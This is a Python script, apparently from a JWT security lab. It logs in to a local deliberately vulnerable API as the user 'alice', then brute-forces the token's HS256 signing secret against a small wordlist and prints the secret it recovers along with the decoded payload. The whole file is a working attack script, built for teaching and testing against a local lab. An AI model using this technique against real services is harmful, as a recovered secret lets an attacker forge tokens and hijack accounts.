"""
attack_1_bruteforce_secret.py

Attack 1: Brute-force the weak JWT secret.

Steps:
  1. Log in as the regular user "alice" against the running vulnerable
     API to obtain a real, validly-signed JWT.
  2. Try to verify that token's signature against a wordlist of common
     secrets using PyJWT. The secret that successfully verifies the
     signature (without raising InvalidSignatureError) is the real
     server secret.

Run the API first:
    python app_vulnerable.py

Then:
    python attack_1_bruteforce_secret.py
"""

import jwt
import os

import requests

# Target defaults to the vulnerable API (5050). For the secure API:
#   TARGET_URL=http://127.0.0.1:5051 python <script>
BASE_URL = os.environ.get("TARGET_URL", "http://127.0.0.1:5050")

# Small wordlist of commonly used weak secrets.
COMMON_SECRETS = [
    "123456", "password", "admin", "letmein", "qwerty",
    "secret", "changeme", "jwtsecret", "supersecret", "test",
]


def main():
    print("=== Attack 1: Brute-force the JWT secret ===\n")

    print("[*] Step 1: logging in as regular user 'alice' to get a real token")
    resp = requests.post(
        f"{BASE_URL}/login",
        json={"username": "alice", "password": "alice123"},
    )
    print(f"    POST /login -> status {resp.status_code}")
    print(f"    body: {resp.text}")

    if resp.status_code != 200:
        print("[-] Could not log in, aborting.")
        return

    token = resp.json().get("token") or resp.json().get("access_token")
    print(f"\n[*] Captured token:\n    {token}\n")

    print("[*] Step 2: trying common secrets against the token signature")
    found_secret = None
    for candidate in COMMON_SECRETS:
        try:
            payload = jwt.decode(token, candidate, algorithms=["HS256"])
            print(f"    tried '{candidate}' -> SUCCESS, signature verified")
            found_secret = candidate
            break
        except jwt.InvalidSignatureError:
            print(f"    tried '{candidate}' -> failed (bad signature)")
        except Exception as exc:
            print(f"    tried '{candidate}' -> error: {exc}")

    print()
    if found_secret:
        print(f"[+] SUCCESS: real JWT secret found = '{found_secret}'")
        print(f"[+] Decoded payload with recovered secret: {payload}")
    else:
        print("[-] FAILED: secret not found in wordlist.")


if __name__ == "__main__":
    main()
